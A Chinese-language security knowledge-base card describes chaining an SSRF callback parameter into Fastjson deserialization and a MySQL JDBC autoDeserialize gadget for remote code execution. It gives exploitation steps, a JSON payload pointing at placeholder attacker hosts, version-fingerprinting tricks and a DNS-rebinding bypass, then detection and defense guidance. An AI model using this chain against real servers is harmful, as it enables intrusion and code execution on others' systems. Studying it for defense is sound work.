---
id: web-java-deser-fastjson-ssrf-callback-body-parse-jdbc-rce
title: SSRF 拉取的可控 JSON 作为 Fastjson 解析入口：回调校验接口的响应体触发 JDBC autoDeserialize 链 RCE
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-ssrf-controlled-response-entry
tags:
- java
- fastjson
- ssrf
- deserialization
- jdbc
- mysql
- autodeserialize
- token-check
- rce
cve: []
severity: critical
confidence: high
affected_versions: Fastjson <=1.2.68；mysql-connector-java 5.1.11-5.1.48、6.0.2-6.0.3、8.0.19 可反序列化（5.1.1-5.1.49 可 SSRF，>8.0.19 可 SSRF）
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1034
  verified_at: '2026-12-10T09:07:30+08:00'
  notes: 已对照原文与全部 19 张图片核对：callBackUrl SSRF→响应体交 Fastjson 解析（cast to Map 报错）、畸形 @type 回显 fastjson-version 1.2.58、127.0.0.1 被拒后域名+DNS 重绑定绕过、JDBC4Connection+autoDeserialize 链与 MySQL_Fake_Server/Y4tacker TemplatesImpl 打包均与原文一致；affected_versions 已由 <=8.0.19 修正为原文逐字区间（5.1.11-5.1.48/6.0.2-6.0.3/8.0.19 反序列化，5.1.1-5.1.49 与 >8.0.19 仅 SSRF，Fastjson<=1.2.68）。卡内无 sources/URL/作者/文章ID；dedup 除自身外均为 related/new（直接 JSON 体入口、可控 JDBC URL 入口与本卡 SSRF 响应体入口不同链）。未验证点：未实机复现。
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-ssrf-callback-body-parse-jdbc-rce/
draft: false
kb_aliases:
- callBackUrl SSRF fastjson 入口
- URL 拉取响应体反序列化
- 远程 JSON 进 Fastjson
- 回调校验接口 SSRF RCE
- checkTokenByUrl fastjson
- SSRF 响应体 autoDeserialize
---

## 一句话结论

当应用把用户提交的 `callBackUrl` 等服务端拉取地址用 HTTP 客户端请求后，直接把响应体交给 Fastjson 解析成 Map，攻击者控制自己服务器的 HTTP 响应即可把任意 JSON 送进 Fastjson；先借畸形 JSON 的报错回显拿到版本（如 fastjson 1.2.58），再提交 `java.lang.AutoCloseable` + MySQL JDBC 连接类的 payload，让目标连接攻击者假 MySQL 服务并反序列化其返回的 gadget，最终 RCE。

## 原理

- **可控响应体即可控反序列化输入**：这类接口（token/回调校验、抓取预览、webhook 验证）常把 URL 参数取回的内容 `JSON.parseObject(body, Map.class)`。服务端拉取的是攻击者 URL，响应体完全由攻击者决定，等价于攻击者直接向一个 Fastjson 解析点提交 JSON。
- **报错即指纹**：响应体非 JSON 时服务端回显 `java.lang.Integer cannot be cast to java.util.Map` 一类异常，说明服务端把响应解析为 Map；提交只含 `{"@type": "java.lang.AutoCloseable"` 的畸形 JSON，异常信息会带出 `fastjson-version 1.2.58` 一类版本串。
- **Fastjson ≤1.2.68 的 JDBC 链**：`@type` 可实例化 `java.lang.AutoCloseable` 期望类下的 MySQL 驱动连接类；连接属性带 `autoDeserialize=true` 与 `statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor` 时，驱动会连接 `hostToConnectTo:portToConnectTo` 指向的"MySQL 服务"，并把服务端在握手/查询响应中返回的字节直接 `readObject`。攻击者用 MySQL_Fake_Server 返回 ysoserial/自定义序列化 gadget 即触发执行。
- **驱动版本决定 payload 结构**：5.1.x 用 `com.mysql.jdbc.JDBC4Connection`（hostToConnectTo/portToConnectTo/info）；6.0.2–6.0.3 用 `com.mysql.cj.jdbc.ha.LoadBalancedMySQLConnection`（proxy.connectionString.url 带完整 JDBC URL）；≤8.0.19 用 `ReplicationMySQLConnection` + `LoadBalancedConnectionProxy` + `ReplicationConnectionUrl` 属性。
- **修复后的绕过面**：若只把 URL 参数修成"禁止字面 IP、放行域名"，攻击者仍可用自有域名（必要时 DNS 重绑定）指向目标，继续让 SSRF 方向可控；若接口只允许特定域名，则需找可回显/可控内容的第三方端点。

## 触发条件

- 存在服务端拉取用户可控 URL 并把响应体用 Fastjson 解析的接口（`callBackUrl`/`url`/`callback` 等参数；常见于 token 校验、回调验签、URL 预览）。
- 解析点可触发 AutoType/期望类实例化（示例 fastjson 1.2.58；≤1.2.68 可用 `AutoCloseable` + JDBC 链，更高版本需对应绕过）。
- 目标可出网访问攻击者的 HTTP 服务与被实例化的 fake MySQL 端口（默认 3306/自定义如 7777）；或存在无出网变体（本地管道/文件）。
- classpath 存在对应版本 mysql-connector-java（5.1.11–5.1.48、6.0.2/6.0.3、≤8.0.19 可反序列化；5.1.1–5.1.49 可做 SSRF 探测）。

## 利用步骤

1. 从前端 JS/历史资产找到返回 URL 参数的接口（如 `checkTokenByUrl` 的 `callBackUrl`），把 URL 指向自有 VPS，确认 VPS 收到目标发起的请求（SSRF 成立）。
2. 让 VPS 返回非 JSON/自定义 JSON，观察响应差异：出现 `cast to java.util.Map` 说明服务端正在解析响应体为 Map；返回畸形 `{"@type": ...` 读报错中的 `fastjson-version`。
3. 启动 MySQL_Fake_Server（Python 3.8+ 分支），按探测到的驱动版本准备 payload；在 fake server 中配置返回 yso gadget 或自定义 `TemplatesImpl` 字节码序列化对象。
4. 让 VPS 对目标本次请求返回 Fastjson JDBC payload（JSON 体），目标解析时实例化 JDBC 连接类并回连 fake MySQL。
5. fake MySQL 在握手/查询响应中返回序列化数据，驱动 `autoDeserialize` 触发 `readObject`；gadget 执行 `ping <dnslog>` 验证出网，再把 bytecode 换成回显马/内存马完成利用。

## PoC

VPS 响应体（5.1.x 驱动示例，`YOUR_DNSLOG`/`FAKE_MYSQL` 为攻击者地址）：

```json
{
  "@type": "java.lang.AutoCloseable",
  "@type": "com.mysql.jdbc.JDBC4Connection",
  "hostToConnectTo": "FAKE_MYSQL",
  "portToConnectTo": 7777,
  "info": {
    "user": "yso_URLDNS_http://YOUR_DNSLOG",
    "password": "pass",
    "statementInterceptors": "com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor",
    "autoDeserialize": "true",
    "NUM_HOSTS": "1"
  },
  "databaseToConnectTo": "dbname",
  "url": ""
}
```

版本探测响应体（只发一半触发解析异常）：

```json
{"@type": "java.lang.AutoCloseable"
```

## 变体与关联

- 与 [[web-java-deser-fastjson-mysql-jdbc-autodeserialize]] 的差异：该卡入口是"直接向 Fastjson 接口提交 JSON 请求体"；本卡入口是"服务端 SSRF 拉取的可控 HTTP 响应体"，多了 cast-to-Map 报错确认、版本回显与 URL 修复绕过三类前置判断，触发条件与验证路径不同。
- 版本/依赖探测方法见 [[web-java-deser-fastjson-recon-version-dependency-probe]]；URL 修复后的域名绕过见 [[web-generic-ssrf-dns-rebinding-double-resolution-bypass]]。
- 自定义 gadget：MySQL_Fake_Server 的 `get_yso_content` 可改为读取本地生成的序列化文件（如 `TemplatesImpl` `_bytecodes` 链），相关原生链见 [[web-java-deser-fastjson-badattribute-jsonarray-templatesimpl-native-chain]]。
- 边界：目标禁用 AutoType/safeMode、响应体解析改用 Jackson/固定 DTO、出站被封且无本地触发变体时链失效。原文目标侧最终 RCE 以文字描述（ping dnslog）为主，截图展示的是本地对 Fastjson 接口的复现与自定义 gadget 打包过程。

## 检测与防御

- 检测：外带 URL 参数（callBackUrl）高频变化并指向陌生域名；出站请求响应体以 `{"@type"` 开头；应用日志出现 `JSONException` 且带 `fastjson-version`；服务器出现异常出站 3306/7777 连接与 MySQL 握手特征。
- 防御：升级 Fastjson 并开启 safeMode、禁用 AutoType；拉取 URL 的响应不要用多态反序列化，改为固定 DTO + 字段白名单；SSRF 防护固定 DNS 解析结果、禁内网/回环/非常规端口并做出站白名单；分离"校验 URL"与"业务解析"的数据边界。
